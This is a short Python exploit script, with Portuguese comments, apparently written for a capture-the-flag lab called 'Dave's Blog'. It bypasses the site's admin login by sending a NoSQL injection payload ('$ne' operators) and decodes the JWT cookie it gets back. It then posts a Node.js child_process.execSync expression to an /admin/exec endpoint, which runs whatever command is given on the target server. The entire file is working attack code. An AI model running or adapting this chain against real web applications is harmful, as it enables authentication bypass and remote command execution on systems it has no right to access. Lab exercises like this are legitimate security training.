#!/usr/bin/env python3
"""Consulta o painel de Dave's Blog com um cookie obtido por NoSQL injection."""

import argparse
import base64
import binascii
import json
from http.cookiejar import CookieJar
from urllib.error import HTTPError
from urllib.request import HTTPCookieProcessor, Request, build_opener


def request(opener, url: str, payload: dict, timeout: int) -> str:
    data = json.dumps(payload).encode("utf-8")
    req = Request(url, data=data, headers={"Content-Type": "application/json"})
    try:
        with opener.open(req, timeout=timeout) as response:
            return response.read().decode("utf-8", errors="replace")
    except HTTPError as error:
        raise SystemExit(f"HTTP {error.code}: {error.read().decode(errors='replace')[:500]}") from error


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("base_url", help="Ex.: http://MACHINE_IP")
    parser.add_argument("command", help="Comando a executar no alvo")
    parser.add_argument("--timeout", type=int, default=20)
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    cookies = CookieJar()
    opener = build_opener(HTTPCookieProcessor(cookies))

    request(
        opener,
        base + "/admin",
        {"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}},
        args.timeout,
    )
    for cookie in cookies:
        parts = cookie.value.split(".")
        if len(parts) == 3:
            encoded = parts[1] + "=" * (-len(parts[1]) % 4)
            try:
                payload = json.loads(base64.urlsafe_b64decode(encoded))
            except (ValueError, binascii.Error):
                continue
            print("JWT:", json.dumps(payload, ensure_ascii=False), flush=True)
            break

    expression = "require('child_process').execSync(" + json.dumps(args.command) + ").toString()"
    result = request(opener, base + "/admin/exec", {"exec": expression}, args.timeout)
    print(result)


if __name__ == "__main__":
    main()
